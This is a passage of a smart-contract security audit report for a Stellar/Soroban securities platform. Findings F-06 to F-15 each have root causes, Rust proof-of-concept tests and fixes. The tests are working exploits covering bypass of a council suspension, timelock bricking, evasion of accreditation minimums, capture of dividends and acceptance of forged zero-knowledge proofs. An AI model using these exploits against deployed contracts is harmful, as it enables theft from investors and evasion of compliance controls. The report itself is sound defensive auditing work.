2. **Signed agreement tampering:** Calling `verify()` on an already-`Active` company resets `Active -> Verified`, bypassing `Error::AlreadySigned` (`lib.rs:168`) and letting the owner re-run `sign_agreement()` to overwrite `agreement_hash`, `payout_bps` (e.g., `5_000` bps down to `1` bps = 0.01%), and `period_secs`.

#### Proof of Concept
Verified in `contracts/contracts/registry/src/test.rs` (`poc_f06_verifier_unsuspends_and_overwrites_agreement`, passing in CI run `49970608704`):

```rust
#[test]
fn poc_f06_verifier_unsuspends_and_overwrites_agreement() {
    let (env, reg, _admin) = setup();
    let owner = Address::generate(&env);
    let id = reg.register(
        &owner,
        &String::from_str(&env, "Andes Craft Brewing"),
        &152,
        &String::from_str(&env, "https://example.com/andes.json"),
    );
    reg.verify(&id, &BytesN::from_array(&env, &[1; 32]));
    reg.sign_agreement(
        &id,
        &BytesN::from_array(&env, &[2; 32]),
        &5_000,
        &31_536_000,
    );
    assert_eq!(reg.company(&id).status, Status::Active);
    assert_eq!(reg.company(&id).payout_bps, 5_000);

    // Council suspends the company.
    reg.suspend(&id);
    assert_eq!(reg.company(&id).status, Status::Suspended);
    assert_eq!(reg.owner_if_active(&id), None);

    // Single-key verifier calls verify() again: bypasses council suspension
    // (Suspended -> Verified) and lets owner re-sign with 1 bps (0.01%).
    reg.verify(&id, &BytesN::from_array(&env, &[3; 32]));
    assert_eq!(reg.company(&id).status, Status::Verified);

    reg.sign_agreement(&id, &BytesN::from_array(&env, &[4; 32]), &1, &31_536_000);
    let c = reg.company(&id);
    assert_eq!(c.status, Status::Active);
    assert_eq!(c.payout_bps, 1);
    assert_eq!(reg.owner_if_active(&id), Some(owner));
}
```

#### Suggested Fix
Guard `verify()` so it can only transition from `Status::Pending`:
```rust
if company.status != Status::Pending {
    panic_with_error!(&env, Error::InvalidState);
}
```
If unsuspending a company is required operationally, expose a separate `admin`-only (timelocked council) `unsuspend(id)` entrypoint that restores `Status::Active` (only if `agreement_hash.is_some()`) without permitting agreement edits.

---

### [F-07] High — Live `gate` Admin Bypasses Timelock, Missing `Timelock` `MIN`/`MAX` Bounds, and Out-of-Date `deploy.sh` Wiring

- **Issue:** #51
- **Required Privilege:** Platform `gate.admin` single hot key (`GA2TYY...GS4`) for instant `gate::set_vk`/`set_admin`; 2-of-3 `council` for L1 `SetOptions` signer rotation and `Timelock` `delay = 0` / `u64::MAX`; deployer running unmodified `scripts/testnet/deploy.sh`
- **Location:** `contracts/contracts/timelock/src/lib.rs:75-83, 118-134, 169-188`, `contracts/contracts/gate/src/lib.rs:187-197`, `scripts/testnet/deploy.sh:22-43`, `scripts/testnet/council.sh:14-19`, `app/src/lib/config.ts:5`
- **Focus Area:** `timelock` + 2-of-3 council

#### Live Testnet On-Chain Verification (Ledger `6,303,665`)
Direct inspection of live instance storage on Stellar Testnet (`https://soroban-testnet.stellar.org`) and account signers on Horizon Testnet (`https://horizon-testnet.stellar.org`) for the contract IDs in `deployments/testnet.env` and `app/src/lib/config.ts` separates live governance state from script drift:

| Live Testnet Entity | Address | On-Chain Admin / Config (Ledger `6,303,665`) | Status vs. Docs (`ARCHITECTURE.md:103`, `/docs/governance`) |
| :--- | :--- | :--- | :--- |
| `registry` | `CCL5K3BT...E66Y2TZ` | `Admin = CCHX6UXE...LEEEGCGZ` (`TIMELOCK`); `Verifier = GA2TYYT6...ZYWDGS4` | **Timelocked on-chain** (does **not** skip delay on live testnet) |
| `offering` | `CCJCRABW...DKYISX5P` | `Config.admin = CCHX6UXE...LEEEGCGZ` (`TIMELOCK`) | **Timelocked on-chain** (does **not** skip delay on live testnet) |
| `timelock` | `CCHX6UXE...LEEEGCGZ` | `Proposer = GAS3HWOI...JBVZWVV` (`COUNCIL`); `Delay = 600` (10 min) | Matches docs |
| `gate` | `CBPU52XU...TCLGDB7N` | `Admin = GA2TYYT6...ZYWDGS4` (same single hot G-account as `registry.Verifier`) | **Skips `Timelock` & council live on-chain** |
| `council` | `GAS3HWOI...JBVZWVV` | Master weight `0`; 3 signers weight `1`; thresholds `low=2, med=2, high=2` | 2-of-3 can rotate L1 signers via `SetOptions` without `Timelock` |

#### Root Cause
Separating **(A) live admin/contract defects** from **(B) out-of-date deployment scripting**:

**A. Live governance delay bypasses and `Timelock` contract defects (hold on live deployment):**
1. **`gate` is controlled by a single un-timelocked hot key on-chain:** Live `gate` admin is `GA2TYYT6...ZYWDGS4` (matching `deploy.sh:36`), giving one server hot key instant control over `gate::set_vk()` and `gate::set_admin()` with zero delay and no council approval.
2. **No `MIN_DELAY` or `MAX_DELAY` in `Timelock`:** `__constructor` (`lib.rs:75`) and `apply_own::set_delay` (`lib.rs:174-178`) accept `delay = 0` (same-ledger execution) and `delay = u64::MAX` (causing `env.ledger().timestamp() + delay(&env)` in `schedule()` at `lib.rs:83` to overflow and permanently brick governance).
3. **No call expiry (`GRACE_PERIOD`) and ignored trailing args in `apply_own`:** Queued calls stay executable forever unless cancelled; `apply_own` inspects only `call.args.get(0)` without verifying `call.args.len() == 1`, allowing duplicate `set_delay`/`set_proposer` calls with trailing junk arguments to produce distinct call IDs and bypass `Error::AlreadyScheduled`.
4. **Classic 2-of-3 council signer rotation skips `Timelock`:** Verified live on Horizon (`high_threshold = 2`, matching `council.sh:18-19`), so any 2 of 3 signers can replace council signers on Layer 1 via classic `SetOptions` with zero timelock delay.
5. **Single-step role transfers:** `timelock::set_proposer`, `registry::set_admin`, `offering::set_admin`, `offering::set_raise_compliance`, and `gate::set_admin` transfer control in one call with no `accept_*` step (and `set_raise_compliance` executes immediately for per-raise compliance).

**B. Out-of-date deployment script (`scripts/testnet/deploy.sh`):**
6. **`deploy.sh` does not deploy or wire `Timelock`:** While the live testnet `registry` and `offering` were subsequently handed over to `TIMELOCK`, `deploy.sh:23, 42` still deploys both with `--admin "$COUNCIL"` directly. Because `app/src/lib/config.ts:5` instructs mainnet operators to run `scripts/testnet/deploy.sh (STELLAR_NETWORK=mainnet)`, an unmodified mainnet deployment would ship `registry` and `offering` without `Timelock`.

#### Impact
On the live testnet deployment, `registry` and `offering` admin calls properly go through `Timelock` (`600s` delay), but `gate::set_vk()` / `gate::set_admin()` and L1 council signer rotation can execute with zero delay, a misconfigured `set_delay(u64::MAX)` permanently bricks `Timelock`, and running `deploy.sh` unmodified for mainnet would deploy `registry` and `offering` un-timelocked.

#### Proof of Concept
Verified `delay = 0`, trailing-arg `AlreadyScheduled` bypass, and `u64::MAX` overflow bricking in `contracts/contracts/timelock/src/test.rs` (`poc_f07_zero_delay_and_trailing_args_and_overflow_brick`, passing in CI run `49970608704`):

```rust
#[test]
fn poc_f07_zero_delay_and_trailing_args_and_overflow_brick() {
    let (env, lock, target, _council) = setup();
    env.mock_all_auths();

    // 1. Trailing junk args produce a distinct call ID for the same set_delay,
    // bypassing AlreadyScheduled while apply_own ignores extra args.
    let id1 = lock.schedule(
        &lock.address,
        &Symbol::new(&env, "set_delay"),
        &vec![&env, 0u64.into_val(&env)],
    );
    let id2 = lock.schedule(
        &lock.address,
        &Symbol::new(&env, "set_delay"),
        &vec![&env, 0u64.into_val(&env), 99u32.into_val(&env)],
    );
    assert_ne!(id1, id2);

    // 2. Setting delay = 0 lets subsequent admin calls execute in the same ledger.
    env.ledger().set_timestamp(1_000 + DELAY);
    lock.execute(&id2);
    assert_eq!(lock.delay(), 0);
    let instant_id = lock.schedule(
        &target.address,
        &Symbol::new(&env, "set_fee"),
        &vec![&env, 777i128.into_val(&env)],
    );
    lock.execute(&instant_id);
    assert_eq!(target.fee(), 777);

    // 3. Setting delay = u64::MAX succeeds, then permanently bricks schedule() via overflow.
    let brick_id = lock.schedule(
        &lock.address,
        &Symbol::new(&env, "set_delay"),
        &vec![&env, u64::MAX.into_val(&env)],
    );
    lock.execute(&brick_id);
    assert_eq!(lock.delay(), u64::MAX);
    let res = lock.try_schedule(
        &lock.address,
        &Symbol::new(&env, "set_delay"),
        &vec![&env, 3_600u64.into_val(&env)],
    );
    assert!(res.is_err());
}
```

#### Suggested Fix
1. Enforce `MIN_DELAY <= delay <= MAX_DELAY` (e.g., `86_400`–`2_592_000` seconds) in `Timelock::__constructor` and `apply_own`, use `checked_add` for `eta`, require `call.args.len() == 1` in `apply_own`, and add a `GRACE_PERIOD` check (`now <= call.eta + GRACE_PERIOD`) in `execute()`.
2. Update `scripts/testnet/deploy.sh` to deploy `Timelock(COUNCIL, MIN_DELAY)` first and set `TIMELOCK` as `admin` of `registry`, `offering`, and `gate` (separating `gate`'s operational `issuer` key for `add_credential`/`revoke` from its timelocked `admin` for `set_vk`/`set_admin`).
3. Use two-step `propose_*` / `accept_*` ownership transfers and require `high-threshold = 3` (or a timelocked smart-account multisig) for council signer rotation.

---

### [F-08] High — Small Reg S or Expired-Attestation Holders Gain Permanent 506(c) Eligibility via `self_certify()`

- **Issue:** #52
- **Required Privilege:** Any existing raise holder (unprivileged investor who invested any small amount, e.g., `$10`, via Reg S or a later-expired verifier attestation)
- **Location:** `contracts/contracts/offering/src/lib.rs:405-423, 804-819`
- **Focus Area:** `offering` as SAC admin (authorize / exemption enforcement)

#### Root Cause
`check_eligible()` computes:
```rust
// contracts/contracts/offering/src/lib.rs:806-815
let met_minimum = raise.terms.exemption != Exemption::RegS
    && amount == 0
    && env.storage().persistent().has(&DataKey::Holder(raise.id, investor.clone()))
    && env.storage().persistent().has(&DataKey::SelfCertified(investor.clone()));
```
When called from `release()` or `authorize_holder()` (`amount == 0`), any existing `Holder` who has ever called permissionless `self_certify()` is treated as having met the `$200,000` / `$1,000,000` SEC Rule 506(c) high-minimum threshold — even if they invested `$10` via Reg S (in a `RegSAnd506c` raise) or `$10` via a now-expired verifier attestation (in a `RegD506c` raise).

#### Impact
A non-accredited holder whose Reg S residency eligibility is revoked (e.g., moved to the US) or whose 506(c) verifier attestation expires can call `self_certify()` once and permanently pass `release()` and `authorize_holder()` without ever meeting the `$200,000` / `$1,000,000` minimum.

#### Proof of Concept
Verified in `contracts/contracts/offering/src/test.rs` (`poc_f08_small_holder_gains_permanent_506c_eligibility`, passing in CI run `49970608704`):

```rust
#[test]
fn poc_f08_small_holder_gains_permanent_506c_eligibility() {
    let s = setup();
    let mut terms = reg_d(&s);
    terms.exemption = Exemption::RegSAnd506c;
    terms.verifier = None;
    let id = open(&s, 10 * USDC, 1_000_000 * USDC, &terms);

    // Alice invests only 10 USDC (far below $200,000) via Reg S.
    let alice = investor(&s, 10 * USDC);
    s.offering.invest(&id, &alice, &(10 * USDC));
    s.env.ledger().set_timestamp(DEADLINE);
    s.offering.finalize(&id);
    s.offering.claim_tokens(&id, &alice);
    assert!(!s.share_sac.authorized(&alice));

    // Alice's Reg S gate eligibility is later revoked (e.g. moved to the US).
    s.gate.set(&alice, &false);
    s.env.ledger().set_timestamp(DEADLINE + YEAR);
    assert_eq!(
        s.offering.try_release(&id, &alice),
        Err(err(Error::NotEligible))
    );

    // Permissionless self_certify() flips met_minimum = true despite only $10 invested.
    s.offering
        .self_certify(&alice, &BytesN::from_array(&s.env, &[1; 32]), &false);
    s.offering.release(&id, &alice);
    assert!(s.share_sac.authorized(&alice));
}
```

#### Suggested Fix
Persist an explicit `DataKey::MetSelfCertMinimum(u32, Address)` flag inside `invest()` **only** when the investor's `total` actually satisfies `SELF_CERTIFIED_MINIMUM` / `ENTITY_SELF_CERTIFIED_MINIMUM` with a valid `SelfCertified` record, and check that key in `check_eligible()`.

---

### [F-09] Medium — Short 14-Day / 120-Day TTLs and Unextended Read-Only Entries Require Archival Restoration During 365-Day Lock-Ups and Periods

- **Issue:** #53
- **Required Privilege:** None (occurs naturally with ledger progression / inactivity)
- **Location:**
  - `contracts/contracts/offering/src/lib.rs:38-40, 289-313, 384, 543-547, 840-878`
  - `contracts/contracts/vault/src/lib.rs:19-21, 125-127, 204-208, 246-250, 298-314`
  - `contracts/contracts/timelock/src/lib.rs:18-20, 75-78, 100-106`
  - `contracts/contracts/registry/src/lib.rs:13-15, 111-115, 237-243`
  - `contracts/contracts/gate/src/lib.rs:40-46, 150-179, 284-294, 351-358`
- **Focus Area:** Storage TTL and rent

#### Root Cause
Storage TTLs across all five contracts are dramatically shorter than the protocol's business lifecycles:

| Contract | Instance TTL | Persistent TTL | Temporary Keys | Actual Lifecycle Horizon | Critical Unextended / RO Keys |
| :--- | :--- | :--- | :---: | :--- | :--- |
| `offering` | 14d (not bumped in `__constructor`, `set_admin`, `set_listing_fee`) | 14d | 0 | 365d Reg D lock-up + multi-year raises | `TokenRaise` (RO in `open_raise`), `Holder` / `SelfCertified` / `Attested` (RO in `check_eligible`), `LockupFrozen` (365d wait), `Contribution` |
| `vault` | 14d (not bumped in `__constructor`, `claim`) | 14d | 0 | 365d dividend periods | `PeriodStart(token, p)` (written once, never bumped, `.unwrap()` RO in `settle()`), `Pool`, `Position` |
| `timelock` | 14d (not bumped in `__constructor`, `execute`, `cancel`) | 14d | 0 | Configurable `delay` (can exceed 14d) | `Call(id)` (hardcoded 14d TTL even if `delay > 14d`) |
| `registry` | 14d (not bumped in `__constructor`, `set_admin`, `set_verifier`) | 14d | 0 | Multi-year company lifecycle | `Company(id)` (RO in `owner_if_active()` without bump) |
| `gate` | 30d (not bumped in `__constructor`, `set_admin`, `set_vk`, `revoke`) | 120d | 0 | 365d `ELIGIBILITY_PERIOD`; permanent `Nullifier` | `Eligible(investor)` (RO in `is_eligible()`), `Nullifier(n)` (RO in `is_nullifier_used()`) |

#### Impact: Extra Restore Step / Cost vs. Permanent Bricking
- **Not permanently bricked (recoverable):** All five contracts use **only `instance()` and `persistent()` storage** (zero `temporary()` entries). Under Soroban state archival, expired persistent and instance entries are archived rather than permanently deleted and can always be restored on-chain. No raise, escrow, vault position, or eligibility record is permanently unrecoverable due to TTL expiry alone. Accordingly, severity is **Medium** (lowered from High).
- **Extra fee on read-write (RW) archival (Protocol 23+ / CAP-66):** Archived persistent/instance entries accessed in the RW footprint (e.g., `Raise` on `finalize()`, `Pool`/`Position` on `lock()`/`unlock()`/`claim()`, `Call` on `execute()`) auto-restore at execution time, adding unexpected restoration fees and footprint resource overhead.
- **Extra `RestoreFootprintOp` transaction required for read-only (RO) keys:** Archived persistent entries accessed in the **RO** footprint (`vault::PeriodStart(token, p)` inside `settle()`, `offering::TokenRaise`/`Holder`/`SelfCertified`/`Attested`, `registry::Company` inside `owner_if_active()`, and `gate::Eligible`/`Nullifier`) cannot auto-restore during a read-only access. Standard calls fail simulation/execution until the caller or operator submits a separate `RestoreFootprintOp` transaction (and `app/src/` currently implements no automatic `RestoreFootprintOp` flow).

#### Proof of Concept (What Was Reproduced vs. Protocol Analysis)
- **Reproduced in local `Env::default()` tests (CI run `49970608704`):** The four tests below directly assert the exact TTL ledger counts written by the contracts (`soroban_sdk::testutils::storage::Persistent::get_ttl`), proving each key's TTL is far shorter than its business lifecycle (`241,920` ledgers / 14d vs. 365-day lock-ups, annual dividend periods, and a 30-day timelock delay; `2,073,600` ledgers / 120d vs. `365d` `ELIGIBILITY_PERIOD`):
  - `offering::test::poc_f09_offering_ttl_shorter_than_lockup`
  - `vault::test::poc_f09_vault_period_start_ttl_short_and_unextended`
  - `timelock::test::poc_f09_timelock_call_ttl_shorter_than_delay`
  - `gate::test::poc_f09_gate_eligible_ttl_shorter_than_period`
- **Not reproduced against live archival state:** We did **not** run a live Soroban RPC / `stellar-core` archival simulation past `liveUntilLedgerSeq` to observe an RO `RestoreFootprintOp` failure or measure exact XLM restoration fees; the RW auto-restore vs. RO `RestoreFootprintOp` operational impact is derived from Soroban Protocol 23 (CAP-66) specification and inspection of which contract paths read keys RO vs. RW (plus confirming `app/src/` has no `RestoreFootprintOp` builder).

```rust
// offering/src/test.rs
#[test]
fn poc_f09_offering_ttl_shorter_than_lockup() {
    use soroban_sdk::testutils::storage::Persistent as _;
    let s = setup();
    let id = open(&s, 10 * USDC, 100 * USDC, &reg_d(&s));
    let alice = Address::generate(&s.env);
    s.usdc_admin.mint(&alice, &(10 * USDC));
    s.offering.attest_accredited(&s.verifier, &alice, &(DEADLINE + YEAR));
    s.offering.invest(&id, &alice, &(10 * USDC));
    s.env.ledger().set_timestamp(DEADLINE);
    s.offering.finalize(&id);
    s.offering.claim_tokens(&id, &alice);

    let (token_ttl, frozen_ttl) = s.env.as_contract(&s.offering.address, || {
        let p = s.env.storage().persistent();
        (
            p.get_ttl(&DataKey::TokenRaise(s.share.address.clone())),
            p.get_ttl(&DataKey::LockupFrozen(id, alice.clone())),
        )
    });
    assert_eq!(token_ttl, TTL_EXTEND_TO);
    assert_eq!(frozen_ttl, TTL_EXTEND_TO);
    assert!(frozen_ttl < 365 * DAY_IN_LEDGERS);
}
```

#### Suggested Fix
1. Increase `TTL_EXTEND_TO` / `PERSISTENT_BUMP` / `INSTANCE_BUMP` to long horizons (e.g., `180–365 days`, capped to network `max_entry_ttl`), and size `timelock::Call(id)` TTL to `max(TTL_EXTEND_TO, delay_ledgers + grace_ledgers)`.
2. Call `env.storage().instance().extend_ttl(...)` in every `__constructor` and every state-mutating entrypoint across all five contracts.
3. Add permissionless `extend_ttl` / keeper helper entrypoints for long-lived keys (`Raise`, `TokenRaise`, `PeriodStart`, `Pool`, `Company`, `Eligible`, `Nullifier`) and operate a periodic off-chain TTL-renewal job.

---

### [F-10] Medium — Permissionless `Vault::start_period()` Lets the First Primary Claimer Capture 100% of Period 1 Dividends

- **Issue:** #54
- **Required Privilege:** Unprivileged (first primary investor to claim tokens, or any external caller immediately after the first lock)
- **Location:** `contracts/contracts/vault/src/lib.rs:196-217`, `contracts/contracts/offering/src/lib.rs:540-541`
- **Focus Area:** Vault accounting

#### Root Cause
`Vault::start_period(token)` has no caller authorization check; anyone may invoke it as soon as `pool.active_total == 0 && pool.pending_total > 0`. After a successful locked raise, primary investors claim their tokens one by one via `offering::claim_tokens()`, which calls `vault::lock()` and places each investor into `pending` (`pending_from = 1`).

#### Impact
The very first investor who calls `claim_tokens()` can immediately call `vault::start_period(share)` in the same ledger. Period 1 starts with only that investor in `active_total`; every other primary investor claiming afterward is pushed into Period 2 (`pending_from = 2`), allowing the first claimer to collect **100%** of Period 1's dividend.

#### Proof of Concept
Verified in `contracts/contracts/vault/src/test.rs` (`poc_f10_first_claimer_front_runs_start_period`, passing in CI run `49970608704`):

```rust
#[test]
fn poc_f10_first_claimer_front_runs_start_period() {
    let s = setup();
    let alice = s.holder(100 * U);
    let bob = s.holder(100 * U);

    // Alice claims/locks first and immediately triggers permissionless start_period.
    s.vault.lock(&s.share, &alice, &(100 * U));
    assert_eq!(s.vault.start_period(&s.share), 1);

    // Bob claims/locks right after; his shares are stuck pending until period 2.
    s.vault.lock(&s.share, &bob, &(100 * U));

    // Period 1 dividend goes 100% to Alice and 0% to Bob.
    s.vault.distribute(&s.share, &s.company, &(100 * U));
    assert_eq!(s.vault.claim(&s.share, &alice), 100 * U);
    assert_eq!(s.vault.claim(&s.share, &bob), 0);
}
```

#### Suggested Fix
Restrict `start_period(token)` to the authorized token distributor / company owner (paired with **F-01**), and start Period 1 only after an announced claim window (or when `offering` batch-locks / marks primary claiming complete).

---

### [F-11] Medium — Zero-Token Rounding Truncation Burns Small Investor USDC and Panics Lock-Up Claims

- **Issue:** #55
- **Required Privilege:** Unprivileged investor (calling `invest` with dust USDC) / company owner (setting `min_ticket = 0` or extreme `max_raise`)
- **Location:** `contracts/contracts/offering/src/lib.rs:333-346, 445-485, 533-548`
- **Focus Area:** `offering` minting

#### Root Cause
`claim_tokens()` computes share tokens via integer division:
```rust
let tokens = contribution * TOKEN_UNIT / raise.price;
```
With `min_ticket = 0` (the default in `demo-company.sh`) and `raise.price > TOKEN_UNIT`, an investor can deposit a positive `contribution` whose computed `tokens == 0`. Furthermore, `open_raise()` does not bound `max_raise <= i128::MAX / TOKEN_UNIT`, allowing `contribution * TOKEN_UNIT` to overflow `i128` for extreme raise caps.

#### Impact
- **Post-lockup:** `finalize()` sends the investor's USDC to the company, then `claim_tokens()` deletes `Contribution` and mints `0` share tokens — permanently losing the investor's USDC.
- **During lock-up:** `VaultClient::lock(..., 0)` panics with `vault::Error::InvalidAmount`, blocking the claim until lock-up ends (after which it still mints `0`).

#### Proof of Concept
Verified in `contracts/contracts/offering/src/test.rs` (`poc_f11_zero_token_truncation_loses_usdc`, passing in CI run `49970608704`):

```rust
#[test]
fn poc_f11_zero_token_truncation_loses_usdc() {
    let s = setup();
    let id = s.offering.open_raise(
        &1,
        &s.share.address,
        &(100 * USDC),
        &(100 * USDC),
        &(200 * USDC),
        &DEADLINE,
        &reg_s(&s),
    );
    let whale = investor(&s, 100 * USDC);
    let small = investor(&s, 5);
    s.offering.invest(&id, &whale, &(100 * USDC));
    s.offering.invest(&id, &small, &5);

    s.env.ledger().set_timestamp(DEADLINE);
    assert_eq!(s.offering.finalize(&id), RaiseState::Succeeded);
    assert_eq!(s.offering.claim_tokens(&id, &small), 0);
    assert_eq!(s.share.balance(&small), 0);
    assert_eq!(s.offering.contribution(&id, &small), 0);
}
```

#### Suggested Fix
- Validate `max_raise <= i128::MAX / TOKEN_UNIT` in `open_raise()`.
- In `invest()`, require `total.checked_mul(TOKEN_UNIT).unwrap() / raise.price > 0` (and optionally reject dust remainder `(amount * TOKEN_UNIT) % raise.price != 0` or require `min_ticket >= ceil(price / TOKEN_UNIT)`).

---

### [F-12] Medium — Pre-Registration `Gate::revoke()` Is Ineffective, Past-`now` Tolerance Extends Expired Credentials, and `check_vk()` Accepts Degenerate Keys

- **Issue:** #56
- **Required Privilege:** Unprivileged credential holder (for pre-registration `revoke()` bypass and past-`now` / unclipped `eligible_until`); `gate.admin` hot key (for `set_vk()` accepting a degenerate verifying key)
- **Location:** `contracts/contracts/gate/src/lib.rs:30-36, 253-259, 327-330, 354, 387-391`, `circuits/residence.circom:97-105`
- **Focus Area:** `gate` (nullifiers, root history, `eligible_until`, revocation)

#### Root Cause
1. **Address-only revocation:** `revoke(investor)` only deletes `DataKey::Eligible(investor)`. If called before `verify_and_register()` (or if the user has an unspent credential), the leaf remains valid in the Merkle tree and can register the revoked address or any fresh Stellar address.
2. **Past-`now` drift + unclipped `eligible_until`:** `now.abs_diff(ts) <= TIME_TOLERANCE` (600s) allows a proof generated with `now = ts - 600` to prove `expiry > now` even if `expiry <= ts` (already expired up to 599s earlier), and `until = now + ELIGIBILITY_PERIOD` grants **365 full days** regardless of when the underlying KYC credential actually expires.
3. **Weak `check_vk()` validation:** `check_vk()` checks only `vk.ic.len() == N_PUBLIC + 1` (`lib.rs:388`). All-zero identity points (`G1`/`G2` infinity) are accepted by `__constructor` and `set_vk()`, causing the BN254 pairing check to accept arbitrary forged proofs (`e(0, _) == 1`).
4. **Renewal & root history constraints:** Fixed `PLATFORM_SCOPE = 1` with permanent nullifiers prevents annual renewal without issuing a new credential leaf; `ROOT_HISTORY = 30` can evict valid proofs during bursty KYC issuance.

#### Impact
- Pre-registration revocation does not stop a credential from registering on-chain.
- Expired or near-expiring KYC credentials obtain a full 365-day on-chain eligibility grant.
- A misconfigured or compromised `set_vk()` can silently disable Groth16 soundness.

#### Proof of Concept
Verified in `contracts/contracts/gate/src/test.rs` (`poc_f12_pre_reg_revoke_ineffective_past_now_and_degenerate_vk`, passing in CI run `49970608704`):

```rust
#[test]
fn poc_f12_pre_reg_revoke_ineffective_past_now_and_degenerate_vk() {
    let s = setup();
    let e = &s.env;

    // 1. Revoking before verify_and_register has no effect.
    s.client.revoke(&s.investor);
    assert!(!s.client.is_eligible(&s.investor));

    // 2. A proof with past `now` (up to TIME_TOLERANCE behind ledger time)
    // still registers for a full 365-day ELIGIBILITY_PERIOD.
    e.ledger().set_timestamp(fx::NOW + TIME_TOLERANCE);
    let until = register(&s).expect("proof with past now succeeds after pre-reg revoke");
    assert_eq!(until, fx::NOW + ELIGIBILITY_PERIOD);
    assert!(s.client.is_eligible(&s.investor));

    // 3. check_vk accepts an all-zero degenerate verifying key.
    let zero_g1 = Bn254G1Affine::from_bytes(BytesN::from_array(e, &[0u8; 64]));
    let zero_g2 = Bn254G2Affine::from_bytes(BytesN::from_array(e, &[0u8; 128]));
    let mut ic = Vec::new(e);
    for _ in 0..(N_PUBLIC + 1) {
        ic.push_back(zero_g1.clone());
    }
    let degenerate_vk = VerifyingKey {
        alpha: zero_g1,
        beta: zero_g2.clone(),
        gamma: zero_g2.clone(),
        delta: zero_g2,
        ic,
    };
    s.client.set_vk(&degenerate_vk);
}
```

#### Suggested Fix
1. Add credential-level revocation (e.g., sparse Merkle tree, epoch-based root rotation, or pre-committed revocation nullifier).
2. Expose a public `min_expiry` (or bounded `expiry_bucket`) in `residence.circom` and compute `eligible_until = min(now + ELIGIBILITY_PERIOD, min_expiry)`.
3. Reject zero/identity points for `alpha`, `beta`, `gamma`, `delta`, and every `ic[i]` inside `check_vk()`.
4. Increase `ROOT_HISTORY` (e.g., `128–256`) and include a renewal epoch in `scope` if self-renewal is desired.

---

### [F-13] Low — Cumulative Rounding Dust in `Vault` and Zombie `Position` Persistence

- **Issue:** Report only (Low)
- **Required Privilege:** Unprivileged (any caller invoking `claim()`)
- **Location:** `contracts/contracts/vault/src/lib.rs:239, 306, 311, 345-355`
- **Focus Area:** Vault accounting / storage

#### Root Cause
1. Floor division in `pool.acc += amount * SCALE / eligible` and `pos.active * (pool.acc - pos.debt) / SCALE` leaves up to `N` stroops per distribution permanently stranded inside `vault` with no sweep/carry-forward mechanism.
2. In `save_position()`, cleanup checks `if *pos == Position::default()` (`lib.rs:347`). After `settle()`, `pos.debt` is set to `pool.acc` (`lib.rs:312`). Whenever `pool.acc != 0`, even a zero-balance stranger calling `claim()` or a holder fully exiting via `unlock()` + `claim()` fails `*pos == Position::default()` and persists a dead `Position { active: 0, pending: 0, pending_from: 0, debt: pool.acc, owed: 0 }` entry.

#### Proof of Concept
Verified in `contracts/contracts/vault/src/test.rs` (`poc_f13_vault_rounding_dust_and_zombie_position`, passing in CI run `49970608704`):

```rust
#[test]
fn poc_f13_vault_rounding_dust_and_zombie_position() {
    let s = setup();
    let a = s.holder(100 * U);
    let b = s.holder(100 * U);
    let c = s.holder(100 * U);
    let stranger = Address::generate(&s.env);

    s.vault.lock(&s.share, &a, &(100 * U));
    s.vault.lock(&s.share, &b, &(100 * U));
    s.vault.lock(&s.share, &c, &(100 * U));
    s.vault.start_period(&s.share);

    s.vault.distribute(&s.share, &s.company, &100);
    let claimed =
        s.vault.claim(&s.share, &a) + s.vault.claim(&s.share, &b) + s.vault.claim(&s.share, &c);
    assert_eq!(claimed, 99);
    assert_eq!(s.usdc.balance(&s.vault.address), 1);

    assert_eq!(s.vault.claim(&s.share, &stranger), 0);
    let persisted = s.env.as_contract(&s.vault.address, || {
        s.env
            .storage()
            .persistent()
            .has(&DataKey::Position(s.share.clone(), stranger.clone()))
    });
    assert!(persisted);
}
```

#### Suggested Fix
Change the cleanup predicate in `save_position()` to `if pos.active == 0 && pos.pending == 0 && pos.owed == 0 { env.storage().persistent().remove(&key); return; }`. Track remainder dust per pool or carry it into the next `distribute()` if exact reconciliation is desired.

---

### [F-14] Low — Compliance Deadlock on Frozen Vault-Locked Holders, Missing State Check in `authorize_holder()`, and Suspended Companies Finalizing Open Raises

- **Issue:** Report only (Low / Design Trade-off)
- **Required Privilege:** Per-raise `compliance` account (vault-locked deadlock); unprivileged caller (`authorize_holder()` on failed raise); suspended company owner or any finalizer (`finalize()` after suspension)
- **Location:** `contracts/contracts/offering/src/lib.rs:445-520, 607-626, 670-687`
- **Focus Area:** Offering / compliance lifecycle

#### Root Cause & Impact
1. **Vault-locked compliance deadlock:** When a holder's shares are locked inside `vault` (mandatory during Reg D 1-year lock-up) and compliance freezes the holder's wallet, `vault::unlock()` fails because the holder's SAC trustline is frozen, while compliance cannot safely `clawback()` from `vault` without breaking vault accounting (**F-04**). Compliance therefore cannot execute a court-ordered clawback on vault-locked shares without either unfreezing the holder first or adding an authorized forced-unlock / vault-aware clawback hook.
2. **`authorize_holder()` omits `raise.state == RaiseState::Succeeded`:** After `lockup_until`, `authorize_holder()` authorizes trustlines even on a `Failed` raise (whose share token should remain inert).
3. **`invest()` / `finalize()` do not re-check `registry::owner_if_active()`:** If the council suspends a fraudulent company while its raise is `Open`, investors can continue depositing USDC and `finalize()` still transfers all escrowed USDC to the suspended company. (Note: `offering` deliberately avoids arbitrary admin seizure of escrow, but blocking new `invest()` deposits for suspended companies—or allowing `finalize()` to treat suspended companies as `Failed` so investors receive automatic USDC refunds—protects investors without giving the platform custody of funds.)

#### Suggested Fix
- Require `raise.state == RaiseState::Succeeded` in `authorize_holder()`.
- Check `RegistryClient::owner_if_active(&raise.company_id).is_some()` in `invest()` (and optionally force `RaiseState::Failed` on `finalize()` if suspended).
- If regulatory clawback of locked shares is required during lock-up, add an `offering`-authorized `vault::force_clawback(token, holder, amount)` that updates `Pool`/`Position` accounting atomically before burning.

---

### [F-15] Informational — Boundary & Input Hardening

- **Issue:** Report only (Informational)
- **Required Privilege:** Company owner (`deadline` overflow); `gate.admin` (`add_credential` duplicate leaf); unprivileged caller (`vault::lock` with `token == usdc`)
- **Location:** `contracts/contracts/offering/src/lib.rs:343`, `contracts/contracts/gate/src/lib.rs:200-250`, `contracts/contracts/vault/src/lib.rs:130`

#### Observations & Fixes
1. **`offering/src/lib.rs:343`:** `deadline + REG_D_LOCKUP_SECS` uses unchecked `u64` addition; replace with `deadline.checked_add(REG_D_LOCKUP_SECS)` to return `Error::InvalidTerms` instead of panicking on near-`u64::MAX` deadlines.
2. **`gate/src/lib.rs:200`:** `add_credential(leaf)` does not reject duplicate leaves (nor `leaf == 0`), allowing an issuer retry bug to waste tree slots and advance `ROOT_HISTORY`. Consider recording inserted leaves or deduplicating off-chain and checking `leaf != 0`.
